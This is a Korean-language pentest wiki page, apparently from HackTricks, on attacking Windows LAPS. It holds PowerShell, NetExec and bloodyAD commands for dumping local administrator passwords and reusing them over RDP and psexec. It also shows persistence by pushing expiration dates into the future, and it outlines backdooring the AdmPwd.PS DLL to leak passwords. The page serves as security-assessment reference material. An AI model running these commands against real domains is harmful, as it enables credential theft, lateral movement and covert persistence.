# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

평가 중에 확인할 수 있는 LAPS 종류는 현재 **2가지**입니다:

- **레거시 Microsoft LAPS**: 로컬 관리자 암호는 **`ms-Mcs-AdmPwd`** 에, 만료 시간은 **`ms-Mcs-AdmPwdExpirationTime`** 에 저장합니다.
- **Windows LAPS** (2023년 4월 업데이트부터 Windows에 기본 제공): 레거시 모드를 계속 에뮬레이션할 수 있지만, 기본 모드에서는 **`msLAPS-*`** 특성을 사용하고 **암호 암호화**, **암호 기록**, 도메인 컨트롤러의 **DSRM 암호 백업**을 지원합니다.

LAPS는 **로컬 관리자 암호**를 관리하여 도메인에 가입된 컴퓨터에서 암호를 **고유하고 무작위로 생성하며 자주 변경**하도록 설계되었습니다. 해당 특성을 읽을 수 있다면 대개 영향을 받는 호스트에서 **로컬 관리자 권한으로 피벗**할 수 있습니다. 많은 환경에서 중요한 것은 암호 자체를 읽는 것뿐 아니라 암호 특성에 대한 **액세스 권한을 위임받은 사용자**를 찾는 일입니다.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>레거시 Microsoft LAPS 특성

도메인의 컴퓨터 개체에 레거시 Microsoft LAPS를 구현하면 다음 두 가지 특성이 추가됩니다:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **일반 텍스트 관리자 암호**
- **`ms-Mcs-AdmPwdExpirationTime`**: **암호 만료 시간**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows LAPS 특성

기본 Windows LAPS는 컴퓨터 개체에 몇 가지 새 특성을 추가합니다:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: 암호화가 활성화되지 않은 경우 JSON으로 저장되는 일반 텍스트 암호 데이터
- **`msLAPS-PasswordExpirationTime`**: 예약된 만료 시간
- **`msLAPS-EncryptedPassword`**: 암호화된 현재 암호
- **`msLAPS-EncryptedPasswordHistory`**: 암호화된 암호 기록
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: 도메인 컨트롤러의 암호화된 DSRM 암호 데이터
- **`msLAPS-CurrentPasswordVersion`**: 최신 롤백 감지 로직에서 사용하는 GUID 기반 버전 추적(Windows Server 2025 포리스트 스키마)

**`msLAPS-Password`** 를 읽을 수 있는 경우, 값은 계정 이름, 업데이트 시간 및 일반 텍스트 암호를 포함하는 JSON 개체입니다. 예:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>활성화 여부 확인

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>LAPS 암호 액세스

**LAPS 원시 정책을 다운로드**한 다음 `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol`에서 **`Parse-PolFile`** 을 사용할 수 있습니다. [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser) 패키지로 이 파일을 사람이 읽을 수 있는 형식으로 변환할 수 있습니다.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>레거시 Microsoft LAPS PowerShell cmdlet

레거시 LAPS 모듈이 설치되어 있으면 일반적으로 다음 cmdlet을 사용할 수 있습니다.

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Windows LAPS PowerShell cmdlet

기본 제공 Windows LAPS에는 새로운 PowerShell 모듈과 cmdlet이 포함되어 있습니다.

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

몇 가지 운영상 세부 사항이 중요합니다.<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** 는 **레거시 LAPS**, **일반 텍스트 Windows LAPS**, **암호화된 Windows LAPS**를 자동으로 처리합니다.
- 암호가 암호화되어 있고 암호를 **읽을** 수는 있지만 **복호화**할 수 없는 경우, cmdlet은 일반 텍스트 암호를 반환할 수 없더라도 **`Source`**, **`DecryptionStatus`** 와 같은 메타데이터를 반환하고, **`AuthorizedDecryptor`** 도 반환합니다.
- **암호화된 Windows LAPS**에서는 **읽기 권한**과 **복호화 권한**이 **서로 다른 제어 항목**입니다. OU 또는 개체에 대한 읽기 액세스 권한이 있다고 해서 **`msLAPS-EncryptedPassword`** 를 복호화할 수 있는 것은 아닙니다.
- **암호 기록**은 **Windows LAPS 암호화**가 활성화된 경우에만 사용할 수 있습니다.
- 도메인 컨트롤러에서는 반환되는 원본이 **`EncryptedDSRMPassword`** 일 수 있습니다.

평가 중에는 **`AuthorizedDecryptor`** 필드를 통해 **어떤 사용자 또는 그룹을 대상으로 블롭이 암호화되었는지** 알 수 있어 유용합니다. 따라서 암호 읽기에 실패하더라도 새로운 권한 상승 대상으로 이어질 수 있습니다.

### PowerView / LDAP

**PowerView**를 사용하면 **누가 암호를 읽을 수 있고 실제로 암호를 읽을 수 있는지**도 확인할 수 있습니다.

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

**`msLAPS-Password`** 를 읽을 수 있으면 반환된 JSON을 파싱해 암호는 **`p`** 에서, 관리 대상 로컬 관리자 계정 이름은 **`n`** 에서 추출합니다.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

최신 배포 환경에서는 이 **`n`** 필드가 중요합니다. **Windows LAPS 자동 계정 관리**는 기본 제공 **`Administrator`** 대신 **사용자 지정 계정**을 대상으로 지정할 수 있으며, 최신 **Windows 11 24H2 / Windows Server 2025** 시스템에서는 해당 계정 이름을 **무작위화**할 수도 있습니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / 원격 도구

최신 도구는 레거시 Microsoft LAPS와 Windows LAPS를 모두 지원합니다.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- 최신 **NetExec** 빌드는 **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`**, **`msLAPS-EncryptedPassword`** 를 지원합니다.
- **`pyLAPS`** 는 Linux에서 **레거시 Microsoft LAPS**를 사용할 때 여전히 유용하지만, **`ms-Mcs-AdmPwd`** 만 대상으로 합니다.
- **`LAPS4LINUX`** 같은 최신 크로스 플랫폼 도구, **`dpapi-ng`** 기반 도구, 그리고 최근 **NetExec** 워크플로도 Windows가 아닌 호스트에서 **네이티브 Windows LAPS**를 처리할 수 있습니다.
- 환경에서 **암호화된 Windows LAPS**를 사용하는 경우, LDAP를 단순히 읽는 것만으로는 충분하지 않습니다. **승인된 복호화 주체** (또는 오프라인 도메인 DPAPI-NG 루트 키 자료와 같은 동등한 복호화 자료)도 필요합니다.<sup>[[5]](#references)</sup>
- **Windows 11 24H2 / Windows Server 2025**에서는 관리되는 로컬 관리자 계정이 항상 **`Administrator`** 라고 가정하지 마세요. 자동 계정 관리 기능은 사용자 지정 계정을 만들고 계정 이름을 무작위로 지정할 수도 있으므로, 대규모로 **`--laps`** 를 사용하기 전에 먼저 **`n`** / **`Account`** 를 통해 계정 이름을 확인하세요.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>디렉터리 동기화 권한 악용

각 컴퓨터 개체에 직접 읽기 권한을 보유하는 대신 도메인 수준의 **디렉터리 동기화** 권한이 있다면, LAPS 역시 활용할 수 있습니다.

**`DS-Replication-Get-Changes`** 와 **`DS-Replication-Get-Changes-In-Filtered-Set`** 또는 **`DS-Replication-Get-Changes-All`** 을 조합하면 기존 **`ms-Mcs-AdmPwd`** 와 같은 **기밀 / RODC 필터링** 특성을 동기화할 수 있습니다. BloodHound에서는 이를 **`SyncLAPSPassword`** 로 모델링합니다. 복제 권한에 대한 배경 정보는 [DCSync](dcsync.md)를 참조하세요.

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit)은 여러 기능을 통해 LAPS 열거를 지원합니다.<sup>[[6]](#references)</sup>\
그중 하나는 **LAPS가 활성화된 모든 컴퓨터**의 **`ExtendedRights`** 를 파싱하는 기능입니다. 이를 통해 **LAPS 암호를 읽도록 위임된** **그룹**을 구체적으로 확인할 수 있으며, 이 그룹에는 보호된 그룹의 사용자가 포함되는 경우가 많습니다.\
도메인에 컴퓨터를 **가입시킨** **계정**은 해당 호스트에 대한 `All Extended Rights`를 받으며, 이 권한으로 **계정**은 **암호를 읽을** 수 있습니다. 열거를 통해 호스트의 LAPS 암호를 읽을 수 있는 사용자 계정을 찾을 수 있습니다. 이를 통해 LAPS 암호를 읽을 수 있는 특정 **AD 사용자**를 표적으로 삼을 수 있습니다.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>NetExec / CrackMapExec으로 LAPS 암호 덤프하기

대화형 PowerShell을 사용할 수 없는 경우 LDAP를 통해 이 권한을 원격으로 악용할 수 있습니다:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

이 명령은 사용자가 읽을 수 있는 모든 LAPS 비밀을 덤프하므로, 다른 로컬 관리자 암호를 사용해 측면 이동을 할 수 있습니다.

## <span class="translation-source-anchor" id="using-laps-password"></span>LAPS 암호 사용

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS 지속성 유지

### <span class="translation-source-anchor" id="expiration-date"></span>만료 날짜

관리자 권한을 얻으면 **암호를 알아내고** **만료 날짜를 미래로 설정하여** 컴퓨터가 **암호**를 **업데이트**하지 못하게 **막을** 수 있습니다.

레거시 Microsoft LAPS:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

네이티브 Windows LAPS에서는 대신 **`msLAPS-PasswordExpirationTime`** 을 사용합니다:

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> 암호는 **관리자**가 **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`** 를 사용하는 경우에도 계속 순환하며, 또는 **정책에서 요구하는 기간보다 긴 암호 만료 기간을 허용하지 않음**이 사용 설정된 경우에도 마찬가지입니다.

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>최신 Windows LAPS의 스냅샷 롤백 관련 주의 사항

오래된 스냅샷 / 이미지 롤백 기법은 최신 **Windows LAPS** 배포 환경에서 **신뢰성이 떨어집니다** . **Windows 11 24H2 / Windows Server 2025**에서 포리스트 스키마에 **`msLAPS-CurrentPasswordVersion`** (**Windows Server 2025 포리스트 스키마**)이 포함된 경우, 클라이언트는 로컬에 캐시된 GUID를 AD에 저장된 값과 비교하고, 롤백으로 **불일치 상태**가 발생하면 암호를 **즉시 순환합니다** .

실제로 이는 스냅샷 기반 지속성이나 이전에 알고 있던 로컬 관리자 암호를 되살리려는 시도가 다음 정상 만료 시점까지 유지되지 않고 빠르게 무력화될 수 있음을 의미합니다.<sup>[[2]](#references)</sup>

이 보호 기능은 **AD 기반 Windows LAPS**에만 적용되며, 되돌린 시스템이 **AD에 다시 인증**할 수 있어야 합니다. 시스템이 더 이상 AD와 통신할 수 없다면 **암호 기록**이나 **AD 백업 액세스**가 여전히 도움이 될 수 있습니다.

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>자동 계정 관리 변조 관련 주의 사항

**자동 계정 관리**가 사용 설정되면 Windows LAPS가 관리 대상 로컬 관리자 계정의 수명 주기를 소유합니다. 해당 계정의 이름을 바꾸거나, 재구성하거나, 그 밖의 방법으로 변조하려는 예상치 못한 시도는 **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`** 오류로 거부될 수 있습니다. 따라서 관리되는 LAPS 계정을 몰래 수정하는 데 의존하는 지속성 기법은 최신 엔드포인트에서 신뢰성이 떨어집니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>AD 백업에서 이전 암호 복구

**Windows LAPS 암호화 및 암호 기록**이 사용 설정되면 탑재된 AD 백업이 추가 비밀 정보 소스가 될 수 있습니다. 탑재된 AD 스냅샷에 액세스하여 **복구 모드**를 사용할 수 있다면, 라이브 DC에 연결하지 않고도 저장된 이전 암호를 조회할 수 있습니다.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

이는 주로 **AD 백업 탈취**, **오프라인 포렌식 악용** 또는 **재해 복구 미디어 액세스** 상황과 관련이 있습니다.

### <span class="translation-source-anchor" id="backdoor"></span>백도어

레거시 Microsoft LAPS의 원본 소스 코드는 [여기](https://github.com/GreyCorbel/admpwd)에서 찾을 수 있으므로, 코드에 백도어를 삽입할 수 있습니다(예를 들어 `Main/AdmPwd.PS/Main.cs`의 `Get-AdmPwdPassword` 메서드에 삽입하여 새 암호를 **유출하거나 어딘가에 저장**하도록 할 수 있습니다).

그런 다음 새 `AdmPwd.PS.dll`을 컴파일해 `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` 경로의 시스템에 업로드하고 수정 시간을 변경합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft LAPS 소개 – 로컬 관리자 암호 솔루션](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Windows Server Active Directory용 Windows LAPS 스키마 및 권한 확장](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Windows LAPS 및 Windows Server Active Directory 시작하기](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Windows LAPS 계정 관리 모드](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [LAPS 2.0 내부 구조 - XPN Infosec 블로그](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
